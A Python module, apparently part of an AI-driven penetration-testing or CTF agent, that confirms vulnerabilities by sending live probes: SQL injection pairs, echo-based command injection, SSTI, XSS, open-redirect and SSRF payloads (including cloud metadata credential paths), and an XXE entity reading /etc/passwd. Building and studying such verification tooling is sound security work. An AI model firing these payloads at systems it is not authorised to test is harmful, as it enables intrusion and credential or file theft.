"""确证引擎：把"判据"从技能文档搬进代码。

为什么要有这个模块：

- 2026-12-03 之前，"到底算不算确认"依赖模型自己读响应后下结论。实测里它会把
  302/0B 的真命中和 200/70B 的兜底页混为一谈，也会把"长度一样"当成"不存在"。
- 判据写进 SKILL.md 只是建议；写进代码才是流程——工具直接返回
  ``confirmed / refuted / inconclusive`` 三态 + 证据，reflector 的 confirmed_vulns
  只认这个结论。

每个 confirm_* 都是"发最少的请求、说清楚为什么"：不中的时候要明确告诉模型
"这次是参数没被解析/会话无效/网络失败"，而不是笼统的"没有漏洞"。
"""

from __future__ import annotations

import hashlib
import json
import logging
import re
from typing import Any, Dict, List, Optional, Sequence, Tuple
from urllib.parse import urljoin, urlsplit

try:
    import structlog

    logger = structlog.get_logger(__name__)
except Exception:  # pragma: no cover
    logger = logging.getLogger(__name__)

CONFIRMED = "confirmed"
REFUTED = "refuted"
INCONCLUSIVE = "inconclusive"

_FLAG_RE = re.compile(r"(?i)\b(?:flag|[a-z0-9_]{2,16}ctf)\{[^{}\s\"'<>]{4,120}\}")
_FILE_MARKERS = ("root:x:0:0", "[fonts]", "uid=", "/bin/bash", "daemon:x:", "www-data:x:")
_SQL_ERROR_RE = re.compile(
    r"(SQL syntax|You have an error in your SQL|Warning:\s*mysqli|ORA-0\d{4}|"
    r"SQLSTATE\[|Unclosed quotation mark|quoted string not properly terminated|"
    r"SQLite3::query|pg_query\(\)|syntax error at or near)",
    re.I,
)
_LOGINISH_RE = re.compile(r"(type\s*=\s*[\"']?password|name\s*=\s*[\"']?password|请输入密码|登录密码|账号登录)",
                          re.I)
_SOFT_TOLERANCE_FLOOR = 8


# ── 基础 ────────────────────────────────────────────────────────────────────
def _send(client: Any, method: str, url: str, session: str = "", timeout: float = 15.0,
          data: Any = None, headers: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
    try:
        kw: Dict[str, Any] = {"method": method, "url": url, "session": session or None,
                              "follow": False, "timeout": timeout}
        if data is not None:
            kw["data"] = data
        if headers:
            kw["headers"] = headers
        r = client.request(**kw)
        return r if isinstance(r, dict) else {"ok": False, "error": "bad_result"}
    except Exception as e:  # noqa: BLE001
        return {"ok": False, "error": str(e)[:200]}


def _status(resp: Dict[str, Any]) -> int:
    try:
        return int(resp.get("status") or 0)
    except Exception:  # noqa: BLE001
        return 0


def _text(resp: Dict[str, Any]) -> str:
    return str(resp.get("text") or "")


def _len(resp: Dict[str, Any]) -> int:
    try:
        return int(resp.get("len") or len(_text(resp)))
    except Exception:  # noqa: BLE001
        return len(_text(resp))


def _digest(resp: Dict[str, Any]) -> str:
    return hashlib.sha1(_text(resp)[:20000].encode("utf-8", "replace")).hexdigest()[:10]


def _tolerance(length: int) -> int:
    return max(_SOFT_TOLERANCE_FLOOR, int(length * 0.03))


def _same(a: Dict[str, Any], b: Dict[str, Any]) -> bool:
    """两次响应是否"实质相同"（状态 + 长度容差 + 正文摘要）。"""
    if _status(a) != _status(b):
        return False
    if abs(_len(a) - _len(b)) > _tolerance(max(_len(a), _len(b))):
        return False
    return _digest(a) == _digest(b)


def _store_integrity(baseline: Dict[str, Any], read: Dict[str, Any]) -> Dict[str, Any]:
    """写后完整性：基线可读、写后触发端变成 5xx/不可解析，就是被写脏了。

    存储型反序列化一旦把一行写成不可反序列化的值（字段缺失/写错参数），
    读取端会从 200 变 500 且不再恢复；此时继续写只会把表写得更死。
    返回 {"damaged": bool, "evidence": str}，damaged=True 时调用方应冻结写链。
    """
    b_status, r_status = _status(baseline), _status(read)
    if b_status and b_status < 500 and r_status >= 500:
        return {"damaged": True,
                "evidence": f"写入后触发端从 {b_status}/{_len(baseline)}B 变成 "
                            f"{r_status}/{_len(read)}B，数据表疑似被写脏"}
    b_text, r_text = _text(baseline).strip(), _text(read).strip()
    b_json = False
    if b_text.startswith(("{", "[")):
        try:
            json.loads(b_text)
            b_json = True
        except Exception:  # noqa: BLE001
            b_json = False
    if b_json:
        try:
            json.loads(r_text)
        except Exception:  # noqa: BLE001
            return {"damaged": True,
                    "evidence": f"写入后触发端返回不再是可解析 JSON"
                                f"（{r_status}/{_len(read)}B），基线已不可用"}
    return {"damaged": False, "evidence": ""}


def _looks_like_login(text: str) -> bool:
    """响应是不是登录页/登录表单（用来区分"没权限"与"没漏洞"）。"""
    body = str(text or "")
    if not body:
        return False
    if re.search(r"(type\s*=\s*[\"']?password)", body, re.I):
        return True
    if re.search(r"(请登录|用户登录|账号登录|登录失败|login|signin|logon)", body, re.I):
        return not re.search(r"(退出|注销|logout|欢迎您|控制台|dashboard)", body, re.I)
    return False


def _origin(url: str) -> str:
    try:
        parts = urlsplit(str(url or ""))
        if parts.scheme and parts.netloc:
            return f"{parts.scheme}://{parts.netloc}"
    except Exception:  # noqa: BLE001
        pass
    m = re.match(r"(https?://[^/\s'\"]+)", str(url or ""))
    return m.group(1) if m else ""


def set_query(url: str, param: str, value: str) -> str:
    """把 URL 里某个 query 参数替换成指定值（没有就追加）。"""
    from urllib.parse import parse_qsl, urlencode, urlunsplit

    parts = urlsplit(str(url or ""))
    pairs = [(k, v) for (k, v) in parse_qsl(parts.query, keep_blank_values=True) if k != param]
    pairs.append((param, str(value)))
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(pairs, doseq=True), parts.fragment))


def _result(verdict: str, *, vuln_type: str, url: str, param: str = "",
            evidence: str = "", probe: str = "", next_step: str = "",
            rows: Optional[List[Dict[str, Any]]] = None,
            weak: bool = False,
            precondition: str = "") -> Dict[str, Any]:
    out = {
        "ok": True,
        "verdict": verdict,
        "confirmed": verdict == CONFIRMED,
        "vuln_type": vuln_type,
        "url": url,
        "param": param,
        "evidence": str(evidence or "")[:1200],
        "probe": probe,
        "next_step": next_step,
        "rows": rows or [],
        "weak": bool(weak),
        "engine": "confirm",
        "precondition": precondition,
    }
    if verdict == CONFIRMED and not out["next_step"]:
        out["next_step"] = "把 evidence 里的原文写进报告，并把这条链标记为已达成；不要再用别的 payload 重复确认。"
    logger.info("confirm_done", verdict=verdict, vuln_type=vuln_type,
                url=str(url)[:110], param=param, precondition=precondition or "-")
    return out


# ── 前置条件：确证之前先确认"打得动、打对地方、有权限" ──────────────────────
PRECONDITION_SESSION = "session_missing"
PRECONDITION_UNREACHABLE = "unreachable"
PRECONDITION_LOGIN = "login_page"
PRECONDITION_HTTP_ERROR = "http_error"

_PRECONDITION_TEXT = {
    PRECONDITION_SESSION: (
        "当前会话没有被验证（回访后台页仍是登录页/非 200）。这次结果不能说明参数行为。"
        "下一步：先用 http_request 登录（POST 登录表单，同 session 回访后台页 200），"
        "或改用已命中的凭据/管理员会话再确证。"
    ),
    PRECONDITION_UNREACHABLE: (
        "基线请求没有拿到响应（status=0/502/503/504，通常是目标下线或代理网关错误）。"
        "这不是“没有漏洞”。下一步：确认目标可达、或换直连重试后再确证。"
    ),
    PRECONDITION_LOGIN: (
        "基线页是登录页/跳转到登录页，说明当前没有后台权限。"
        "下一步：先拿到有效会话，再对同一 URL 确证。"
    ),
    PRECONDITION_HTTP_ERROR: (
        "基线请求返回 4xx/5xx（服务端拒绝或出错），无法作为对照。"
        "下一步：换成动作页或先确认该入口真的存在，再确证。"
    ),
}


def _session_cookies(session: str) -> Dict[str, str]:
    """从事实层已观测到的 Cookie 事实里，找一个可以塞进会话的集合。"""
    try:
        from . import caido_facts as _facts
        store = _facts.for_session()
        for f in store.all(_facts.T_AUTH_COOKIE):
            value = getattr(f, "value", None)
            if isinstance(value, dict):
                pairs = value.get("pairs") or value.get("cookies") or {}
                if isinstance(pairs, dict):
                    clean = {str(k): str(v) for k, v in pairs.items() if str(v).isascii()}
                    if clean:
                        return clean
    except Exception:  # noqa: BLE001
        pass
    return {}


def heal_session(client: Any, url: str, session: str = "auth") -> Dict[str, Any]:
    """把事实层里观测到的 Cookie 注入会话再验一次；失败返回 verified=False。"""
    out: Dict[str, Any] = {"healed": False, "verified": False, "session": session}
    cookies = _session_cookies(session)
    if not cookies:
        return out
    try:
        setter = getattr(client, "set_cookies", None)
        if callable(setter):
            setter(session, cookies, url)
            out["healed"] = True
            out["count"] = len(cookies)
    except Exception as e:  # noqa: BLE001
        out["error"] = str(e)[:120]
        return out
    try:
        from .semantics import verify_session
        v = verify_session(client, url, session=session)
        out["verified"] = bool(v.get("verified"))
        out["evidence"] = str(v.get("evidence") or "")[:200]
    except Exception as e:  # noqa: BLE001
        out["error"] = str(e)[:120]
    return out


def preflight(client: Any, url: str, session: str = "") -> Dict[str, Any]:
    """确证前置检查：可达性 → 登录页 → 会话有效性（可自动用 Cookie 事实修复）。"""
    resp = _send(client, "GET", url, session=session, timeout=10.0)
    status = _status(resp)
    if status in (0, 502, 503, 504):
        return {"ok": False, "precondition": PRECONDITION_UNREACHABLE,
                "status": status, "next_step": _PRECONDITION_TEXT[PRECONDITION_UNREACHABLE]}
    body = _text(resp)
    # 只有"带了会话却仍落在登录页"才说明会话无效；公开页面（文章/论坛）常常自带会员登录框，
    # 不能据此拦截无条件的确证（2026-12-03 线上靶场实测：文章页被误判 login_page，SQLi 确证全被挡）。
    if session and _looks_like_login(body):
        return {"ok": False, "precondition": PRECONDITION_LOGIN,
                "status": status, "next_step": _PRECONDITION_TEXT[PRECONDITION_LOGIN]}
    if status >= 400:
        return {"ok": False, "precondition": PRECONDITION_HTTP_ERROR,
                "status": status, "next_step": _PRECONDITION_TEXT[PRECONDITION_HTTP_ERROR]}
    if session:
        # 纯 JSON 接口没有“后台页标记”可校验；能拿到非登录页 JSON 就放行，
        # 由具体确证函数用“写入后回读是否带标记”判断权限是否真的生效。
        if str(body or "").lstrip()[:1] in ("{", "["):
            return {"ok": True, "status": status, "json": True}
        try:
            from .semantics import verify_session
            v = verify_session(client, url, session=session, strict=False)
        except Exception:  # noqa: BLE001
            v = {"verified": True}
        if not v.get("verified"):
            healed = heal_session(client, url, session)
            if not healed.get("verified"):
                return {"ok": False, "precondition": PRECONDITION_SESSION,
                        "status": status, "healed": healed,
                        "next_step": _PRECONDITION_TEXT[PRECONDITION_SESSION]}
            logger.info("confirm_preflight_session_healed", url=str(url)[:100], session=session)
    return {"ok": True, "status": status}


def _blocked(kind: str, pre: Dict[str, Any], url: str, param: str = "") -> Dict[str, Any]:
    reason = perr = pre.get("precondition") or "unknown"
    logger.warning("confirm_blocked", kind=kind, reason=reason,
                   url=str(url)[:110], status=pre.get("status"))
    return _result(INCONCLUSIVE, vuln_type=kind, url=url, param=param,
                   evidence=f"前置条件不满足：{reason}（status={pre.get('status')}）",
                   probe=f"未执行确证：{_PRECONDITION_TEXT.get(reason, '前置条件不满足')}",
                   next_step=pre.get("next_step") or "",
                   precondition=reason)


# ── 文件读取 ────────────────────────────────────────────────────────────────
def confirm_file_read(client: Any, url: str, param: str = "", value: str = "/flag",
                      *, method: str = "GET", session: str = "",
                      baseline_url: str = "", max_variants: int = 8,
                      timeout: float = 15.0) -> Dict[str, Any]:
    """任意文件读取判据：正文里出现 flag/系统文件特征才算确认。"""
    from . import response_diff as rd

    if not url:
        return {"ok": False, "error": "url 为空", "verdict": INCONCLUSIVE}
    pre = preflight(client, url, session)
    if not pre.get("ok"):
        return _blocked("任意文件读取", pre, url, param)
    base_url = baseline_url or (set_query(url, param, value) if param else url)
    diff = rd.run(client, url, None, param=param, method=method, session=session,
                  timeout=timeout, max_variants=max_variants)
    if not diff.get("ok"):
        return _result(INCONCLUSIVE, vuln_type="任意文件读取", url=url, param=param,
                       probe=f"请求失败：{diff.get('error')}；不能据此判为不存在",
                       next_step="先确认目标可达/会话有效，再重试本工具。")
    rows = diff.get("tried") or []
    artifacts = diff.get("artifacts") or []
    hit_text = ""
    hit_row = {}
    for row in rows:
        body = str(row.get("excerpt") or "")
        if _FLAG_RE.search(body) or any(m in body for m in _FILE_MARKERS):
            hit_text = body
            hit_row = row
            break
    if artifacts:
        _hit_url = str((hit_row or {}).get("url") or url)
        _variant = str((hit_row or {}).get("variant") or (diff.get("best") or {}).get("variant") or "")
        return _result(CONFIRMED, vuln_type="任意文件读取", url=_hit_url, param=param,
                       evidence=f"命中目标物：{artifacts[0]}（{hit_text[:400] or diff.get('best_text', '')[:400]}）",
                       probe=f"已确认：参数 {param or '(path)'} 接受 {_variant!r} 形态并返回文件内容",
                       rows=rows)
    if hit_text:
        _hit_url = str((hit_row or {}).get("url") or url)
        _variant = str((hit_row or {}).get("variant") or "")
        return _result(CONFIRMED, vuln_type="任意文件读取", url=_hit_url, param=param,
                       evidence=hit_text[:600],
                       probe=f"已确认：响应正文包含系统文件特征（root:x:0:0 等），命中变体 {_variant!r}", rows=rows)
    # JSON 接口误用守卫：{code,msg} 这类响应不具备文件读取特征
    try:
        for _row in (rows or []):
            _body = str(_row.get("excerpt") or "").lstrip()
            if _body.startswith("{") and ('"code"' in _body or '"msg"' in _body) \
                    and not _FLAG_RE.search(_body) and not any(m in _body for m in _FILE_MARKERS):
                return _result(REFUTED, vuln_type="任意文件读取", url=url, param=param,
                               probe="目标是 JSON 接口（{code,msg}），不具备文件读取特征：排除 file_read",
                               next_step="该接口改用 confirm_sqli / confirm_idor / confirm_cmdi 等")
    except Exception:  # noqa: BLE001
        pass
    verdicts = {str(r.get("verdict")) for r in rows}
    if "different" in verdicts:
        best = diff.get("best") or {}
        return _result(INCONCLUSIVE, vuln_type="任意文件读取", url=url, param=param,
                       evidence=str(best.get("excerpt") or "")[:400],
                       probe="有差异但没有文件内容特征：参数被解析了，但读到的不是目标文件；换路径/扩大变体",
                       next_step="换目标路径（/flag、../../flag、/etc/passwd）或改用 response_diff 手动比对。",
                       rows=rows)
    if verdicts and verdicts <= {"same"}:
        # 全同有两种完全不同的事实含义：参数不被当路径，或者**根本没登录**。
        # 先看基线是不是登录页/跳转——否则会把"会话无效"错报成"不存在这漏洞"。
        base_text = str((diff.get("baseline") or {}).get("excerpt") or "")
        base_row = (diff.get("tried") or [{}])[0] if (diff.get("tried") or []) else {}
        base_status = 0
        try:
            base_status = int((diff.get("baseline") or {}).get("status") or 0)
        except Exception:  # noqa: BLE001
            base_status = 0
        if _looks_like_login(base_text) or base_status in (301, 302, 303):
            return _result(INCONCLUSIVE, vuln_type="任意文件读取", url=url, param=param,
                           probe=f"全部 {len(rows)} 个变体都停在登录页/跳转（基线 {base_status}）："
                                 f"当前会话没有后台权限，这次结果不能说明参数行为",
                           next_step="先用 cred_spray/verify_session 确认会话能进后台，再用本工具。",
                           rows=rows, weak=True)
        return _result(REFUTED, vuln_type="任意文件读取", url=url, param=param,
                       probe=f"全部 {len(rows)} 个变体与基线同长同摘要（基线 {base_url[:80]}）：参数未被当作路径解析，"
                             f"换参数名/换入口再用本工具，不要写“不存在”",
                       rows=rows)
    return _result(INCONCLUSIVE, vuln_type="任意文件读取", url=url, param=param,
                   probe="变体全部请求失败（网络/代理），不能说明参数行为",
                   next_step="先验证目标可达（http_request 打首页），再重试。", rows=rows)


# ── SQL 注入 ────────────────────────────────────────────────────────────────
_DEFAULT_SQLI_PAIRS: Tuple[Tuple[str, str], ...] = (
    ("' AND '1'='1", "' AND '1'='2"),
    ("1 AND 1=1", "1 AND 1=2"),
    ("' OR '1'='1", "' OR '1'='2"),
)


def confirm_sqli(client: Any, url: str, param: str, *, method: str = "GET",
                 session: str = "", pairs: Optional[Sequence[Tuple[str, str]]] = None,
                 timeout: float = 15.0) -> Dict[str, Any]:
    """布尔盲注判据：同参数下"真条件/假条件"响应必须不同，才算确认。"""
    if not url or not param:
        return {"ok": False, "error": "url/param 为空", "verdict": INCONCLUSIVE}
    pre = preflight(client, url, session)
    if not pre.get("ok"):
        return _blocked("SQL注入", pre, url, param)
    pairs = list(pairs or _DEFAULT_SQLI_PAIRS)
    rows: List[Dict[str, Any]] = []
    error_hit = ""
    diff_hit: Optional[Dict[str, Any]] = None
    for true_p, false_p in pairs:
        r_true = _send(client, method, set_query(url, param, true_p), session, timeout)
        r_false = _send(client, method, set_query(url, param, false_p), session, timeout)
        row = {
            "true_payload": true_p, "false_payload": false_p,
            "true": [_status(r_true), _len(r_true)],
            "false": [_status(r_false), _len(r_false)],
            "same": _same(r_true, r_false),
        }
        rows.append(row)
        for resp in (r_true, r_false):
            m = _SQL_ERROR_RE.search(_text(resp))
            if m:
                error_hit = _text(resp)[max(0, m.start() - 80): m.start() + 240]
                break
        if not row["same"] and diff_hit is None:
            diff_hit = row
        if error_hit:
            break
    if error_hit:
        return _result(CONFIRMED, vuln_type="SQL注入", url=url, param=param,
                       evidence=error_hit[:600],
                       probe="已确认：响应里出现数据库报错原文（错误型注入）",
                       rows=rows)
    if diff_hit:
        return _result(CONFIRMED, vuln_type="SQL注入", url=url, param=param,
                       evidence=(f"真条件 {diff_hit['true_payload']!r} → {diff_hit['true']}，"
                                 f"假条件 {diff_hit['false_payload']!r} → {diff_hit['false']}（响应不同）"),
                       probe="已确认：布尔条件改变导致响应变化（布尔型注入）",
                       rows=rows)
    if rows and all(r["same"] for r in rows):
        return _result(REFUTED, vuln_type="SQL注入", url=url, param=param,
                       probe=f"{len(rows)} 组真假条件响应完全一致：参数未被拼进 SQL（或被过滤）。"
                             f"换参数/换注入点再用，不要写“不存在”",
                       rows=rows)
    return _result(INCONCLUSIVE, vuln_type="SQL注入", url=url, param=param,
                   probe="部分请求失败，无法判定", rows=rows)


# ── 越权 ────────────────────────────────────────────────────────────────────
def confirm_idor(client: Any, url: str, param: str = "id", *,
                 method: str = "GET", session_auth: str = "auth", session_anon: str = "",
                 candidates: Sequence[Any] = (1, 2, 100, 0),
                 timeout: float = 15.0) -> Dict[str, Any]:
    """越权判据：同一资源"有会话能读、无会话读不到"才算确认。"""
    if not url:
        return {"ok": False, "error": "url 为空", "verdict": INCONCLUSIVE}
    pre = preflight(client, url, session_auth)
    if not pre.get("ok"):
        return _blocked("越权访问", pre, url, param)
    rows: List[Dict[str, Any]] = []
    ok_row: Optional[Dict[str, Any]] = None
    for cid in candidates:
        target = set_query(url, param, str(cid)) if param else url
        authed = _send(client, method, target, session_auth, timeout)
        anon = _send(client, method, target, session_anon, timeout)
        row = {"id": str(cid), "auth": [_status(authed), _len(authed)],
               "anon": [_status(anon), _len(anon)]}
        rows.append(row)
        if _status(authed) in (200, 201, 206) and not _LOGINISH_RE.search(_text(authed)):
            anon_blocked = _status(anon) not in (200, 201, 206) and _status(anon) != 0
            differs = (not anon.get("ok")) or _digest(authed) != _digest(anon)
            if anon_blocked or (differs and _len(authed) > 0):
                row["verdict"] = CONFIRMED
                ok_row = row
                break
        row["verdict"] = REFUTED if _same(authed, anon) else INCONCLUSIVE
    if ok_row:
        return _result(CONFIRMED, vuln_type="越权访问", url=url, param=param,
                       evidence=(f"{param}={ok_row['id']}：带会话 {ok_row['auth']}，"
                                 f"无会话 {ok_row['anon']}（无会话读不到/内容不同）"),
                       probe="已确认：同资源在无会话下被拒绝或无内容，带会话可读",
                       rows=rows)
    if rows and all(r["verdict"] == REFUTED for r in rows):
        return _result(REFUTED, vuln_type="越权访问", url=url, param=param,
                       probe="有会话/无会话响应一致：该入口没有按会话区分（或本来就公开）",
                       rows=rows)
    return _result(INCONCLUSIVE, vuln_type="越权访问", url=url, param=param,
                   probe="没有出现“带会话 200、无会话读不到”的组合：可能 id 不存在或入口需要别的参数",
                   next_step="先用 enumerate_actions 拿真实 id/参数，再重试。", rows=rows)


# ── 上传 ────────────────────────────────────────────────────────────────────
def confirm_upload(client: Any, url: str, *, field: str = "file", method: str = "POST",
                   filename: str = "probe.txt", content: str = "confirm-probe",
                   session: str = "", timeout: float = 20.0) -> Dict[str, Any]:
    """上传判据（弱证据）：接受 multipart 且不回显错误，才算“上传点可用”。"""
    if not url:
        return {"ok": False, "error": "url 为空", "verdict": INCONCLUSIVE}
    if session:
        # 上传点通常是 POST-only，GET 探测会 405，这里只验会话、不验可达性
        try:
            from .semantics import verify_session
            if not verify_session(client, url, session=session).get("verified"):
                healed = heal_session(client, url, session)
                if not healed.get("verified"):
                    return _blocked("上传点", {
                        "precondition": PRECONDITION_SESSION,
                        "status": 0,
                        "next_step": _PRECONDITION_TEXT[PRECONDITION_SESSION],
                    }, url)
        except Exception:  # noqa: BLE001
            pass
    # HttpClient 没有 files 参数：自己拼 multipart 正文，用 data + 显式 Content-Type 发。
    boundary = "----confirm-" + hashlib.sha1(str(url).encode("utf-8")).hexdigest()[:12]
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"Content-Type: text/plain\r\n\r\n{content}\r\n"
        f"--{boundary}--\r\n"
    ).encode("utf-8")
    headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
    resp = _send(client, method, url, session, timeout, data=body, headers=headers)
    status = _status(resp)
    body = _text(resp)
    if status in (200, 201, 202) and not re.search(r"(not allowed|invalid|forbidden|拒绝|不允许|格式错误)", body, re.I):
        return _result(CONFIRMED, vuln_type="文件上传", url=url,
                       evidence=f"POST multipart → {status}/{_len(resp)}B：{body[:300]}",
                       probe="疑似确认：服务端接受了 multipart 上传（弱证据，需再验证落地路径/可执行性）",
                       weak=True,
                       next_step="用 http_request 取回上传后的路径，确认能读取/执行，再升级结论。")
    if status == 0:
        return _result(INCONCLUSIVE, vuln_type="文件上传", url=url,
                       probe=f"请求没发出去：{resp.get('error')}", weak=True)
    return _result(REFUTED, vuln_type="文件上传", url=url,
                   probe=f"上传被拒或不受支持：{status}/{_len(resp)}B", weak=True)


# ── 注入类通用判据（命令注入/模板注入/XSS/开放重定向）──────────────────────
def _unique_marker(prefix: str = "tsec") -> str:
    import secrets

    return prefix + secrets.token_hex(5)


def confirm_injection(client: Any, url: str, param: str,
                      payloads: Sequence[Tuple[str, str]], vuln_type: str = "",
                      marker: str = "", *, method: str = "GET",
                      session: str = "", baseline_value: str = "1",
                      timeout: float = 15.0) -> Dict[str, Any]:
    """注入类判据：payload 必须产生"独有标记"才算确认。

    - 标记出现在响应里 → confirmed（证明载荷被执行/原样反射，而不是"页面变了"）
    - 只出现差异、没有标记 → inconclusive（被解析/被过滤，换编码再试）
    - 全部与基线一致 → refuted
    """
    if not url or not param:
        return {"ok": False, "error": "url/param 为空", "verdict": INCONCLUSIVE}
    pre = preflight(client, url, session)
    if not pre.get("ok"):
        return _blocked(vuln_type or "注入", pre, url, param)
    mk = marker or _unique_marker()
    rows: List[Dict[str, Any]] = []
    base = _send(client, method, set_query(url, param, baseline_value), session, timeout)
    hit: Optional[Dict[str, Any]] = None
    for variant, tpl in payloads:
        payload = str(tpl).replace("{marker}", mk)
        resp = _send(client, method, set_query(url, param, payload), session, timeout)
        txt = _text(resp)
        rows.append({"variant": variant, "payload": payload[:160],
                     "status": _status(resp), "len": _len(resp),
                     "same": _same(base, resp)})
        if mk in txt:
            hit = {"variant": variant, "payload": payload, "text": txt}
            break
    if hit:
        return _result(CONFIRMED, vuln_type=vuln_type, url=url, param=param,
                       evidence=f"标记 {mk} 出现在响应正文：{hit['text'][:400]}",
                       probe=f"已确认：{hit['variant']} 载荷生效（执行/未转义反射）",
                       rows=rows)
    if any(r.get("same") is False for r in rows):
        best = next((r for r in rows if r.get("same") is False), {})
        return _result(INCONCLUSIVE, vuln_type=vuln_type, url=url, param=param,
                       probe=f"响应与基线不同（变体 {best.get('variant')}）但没有标记；"
                             f"疑似被解析/过滤，换编码或换上下文参数再试",
                       next_step="换 URL/双写/大小写编码，或改时间盲注/布尔盲审判据。", rows=rows)
    return _result(REFUTED, vuln_type=vuln_type, url=url, param=param,
                   probe="所有载荷与基线一致，未观察到执行或反射", rows=rows)


def confirm_cmdi(client: Any, url: str, param: str, *, method: str = "GET",
                 session: str = "", value: str = "1", timeout: float = 15.0) -> Dict[str, Any]:
    """命令注入判据：用 echo 打独有标记，分号/竖线/命令替换/反引号都要试。"""
    mk = _unique_marker("cmdi")
    payloads = [
        ("分号", f"1; echo {mk}"),
        ("竖线", f"1 | echo {mk}"),
        ("命令替换", f"1$(echo {mk})"),
        ("反引号", f"1`echo {mk}`"),
    ]
    return confirm_injection(client, url, param, payloads, "命令注入", marker=mk,
                             method=method, session=session,
                             baseline_value=value, timeout=timeout)


def confirm_ssti(client: Any, url: str, param: str, *, method: str = "GET",
                 session: str = "", timeout: float = 15.0) -> Dict[str, Any]:
    """SSTI 判据：模板引擎会算出随机乘积，页面出现乘积才算确认。"""
    n1 = 1000 + (hash((url, param)) % 8000)
    n2 = 7 + (hash((param, url)) % 90)
    product = str(n1 * n2)
    payloads = [
        ("双花括号", f"{{{{{n1}*{n2}}}}}"),
        ("美元花括号", f"${{{n1}*{n2}}}"),
        ("JSP", f"<%= {n1}*{n2} %>"),
    ]
    return confirm_injection(client, url, param, payloads, "模板注入", marker=product,
                             method=method, session=session, timeout=timeout)


def confirm_xss(client: Any, url: str, param: str, *, method: str = "GET",
                session: str = "", timeout: float = 15.0) -> Dict[str, Any]:
    """反射型 XSS 判据：完整的脚本片段必须原样出现在响应里（转义不算）。"""
    mk = _unique_marker("xss")
    payload = f"<script>alert('{mk}')</script>"
    payloads = [("script", payload), ("img", f"<img src=x onerror=alert('{mk}')>")]
    return confirm_injection(client, url, param, payloads, "反射型 XSS", marker=payload,
                             method=method, session=session, timeout=timeout)


def confirm_redirect(client: Any, url: str, param: str, *, method: str = "GET",
                     session: str = "", timeout: float = 15.0) -> Dict[str, Any]:
    """开放重定向判据：跳到外域且 Location/正文里带独有标记。"""
    mk = _unique_marker("redir")
    payloads = [
        ("协议相对", f"//example.com/{mk}"),
        ("绝对地址", f"https://example.com/{mk}"),
        ("反斜杠", f"\\\\example.com\\{mk}"),
    ]
    return confirm_injection(client, url, param, payloads, "开放重定向", marker=mk,
                             method=method, session=session, timeout=timeout)


def confirm_ssrf(client: Any, url: str, param: str, *,
                 probes: Optional[Sequence[Tuple[str, str]]] = None,
                 method: str = "GET", session: str = "", timeout: float = 15.0) -> Dict[str, Any]:
    """SSRF 判据：参数改成内网/回连地址后，响应必须出现回连服务独有的标记。"""
    if not url or not param:
        return {"ok": False, "error": "url/param 为空", "verdict": INCONCLUSIVE}
    pre = preflight(client, url, session)
    if not pre.get("ok"):
        return _blocked("SSRF", pre, url, param)
    mk = _unique_marker("ssrf")
    probes = list(probes or [
        ("云元数据", "http://169.254.169.254/latest/meta-data/"),
        ("回环", "http://127.0.0.1/"),
        ("带标记回连", f"http://127.0.0.1:9/{mk}"),
    ])
    base = _send(client, method, set_query(url, param, "http://example.com/"), session, timeout)
    rows: List[Dict[str, Any]] = []
    markers = ("ami-id", "security-credentials", "meta-data", "INTERNAL-OK", "SSRF-OK", mk)
    for variant, probe in probes:
        resp = _send(client, method, set_query(url, param, probe), session, timeout)
        txt = _text(resp)
        rows.append({"variant": variant, "probe": probe[:160], "status": _status(resp),
                     "len": _len(resp), "same": _same(base, resp)})
        hit = next((m for m in markers if m in txt), "")
        if hit:
            return _result(CONFIRMED, vuln_type="SSRF", url=url, param=param,
                           evidence=f"参数 {param} 拉取 {probe} 后响应出现标记 {hit}: {txt[:300]}",
                           probe="已确认：服务端代发了对 " + probe + " 的请求（标记 " + hit + "）",
                           rows=rows)
    if any(r.get("same") is False for r in rows):
        best = next((r for r in rows if r.get("same") is False), {})
        return _result(INCONCLUSIVE, vuln_type="SSRF", url=url, param=param,
                       probe=f"响应与基线不同（{best.get('variant')}），但没有回连标记；"
                             f"可能是参数被忽略/过滤，或用带外域名再证",
                       next_step="换 dnslog/HTTP 回连地址，或改 POST body 参数再试。", rows=rows)
    return _result(REFUTED, vuln_type="SSRF", url=url, param=param,
                   probe="所有内网/回连地址与基线一致，未观察到代发请求", rows=rows)


def confirm_xxe(client: Any, url: str, *, param: str = "xml", body: str = "",
                method: str = "POST", session: str = "", timeout: float = 15.0) -> Dict[str, Any]:
    """XXE 判据：外部实体读 /etc/passwd 或 win.ini，响应出现文件内容才算确认。"""
    if not url:
        return {"ok": False, "error": "url 为空", "verdict": INCONCLUSIVE}
    pre = preflight(client, url, session)
    if not pre.get("ok"):
        return _blocked("XXE", pre, url, "")
    doc = body or ('<?xml version="1.0" encoding="UTF-8"?>'
                   '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                   '<root>&xxe;</root>')
    headers = {"Content-Type": "application/xml"}
    base = _send(client, method, url, session, timeout, data="<root>1</root>", headers=headers)
    resp = _send(client, method, url, session, timeout, data=doc, headers=headers)
    txt = _text(resp)
    rows = [{"variant": "xxe", "status": _status(resp), "len": _len(resp),
             "same": _same(base, resp), "payload": doc[:160]}]
    if re.search(r"root:[^:\s]*:\d+:\d+:", txt) or "[fonts]" in txt or "[extensions]" in txt:
        return _result(CONFIRMED, vuln_type="XXE", url=url, param=param,
                       evidence=f"外部实体回显文件内容: {txt[:300]}",
                       probe="已确认：DOCTYPE 实体被解析并回显本地文件", rows=rows)
    if not _same(base, resp):
        return _result(INCONCLUSIVE, vuln_type="XXE", url=url, param=param,
                       probe="带实体的 XML 与基线不同，但没有文件内容；可能是盲 XXE（走外带）",
                       next_step="改用外部实体请求 dnslog/HTTP 回连，或换 SOAP/参数位置。", rows=rows)
    return _result(REFUTED, vuln_type="XXE", url=url, param=param,
                   probe="带实体与不带实体的响应一致，实体未被解析", rows=rows)


def _b64url(data: bytes) -> str:
    import base64
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _jwt_parts(token: str) -> Optional[Tuple[Dict[str, Any], Dict[str, Any]]]:
    try:
        import base64
        import json
        parts = str(token or "").split(".")
        if len(parts) < 2:
            return None
        def dec(x: str) -> Dict[str, Any]:
            pad = "=" * (-len(x) % 4)
            return json.loads(base64.urlsafe_b64decode(x + pad).decode("utf-8", "replace"))
        return dec(parts[0]), dec(parts[1])
    except Exception:  # noqa: BLE001
        return None


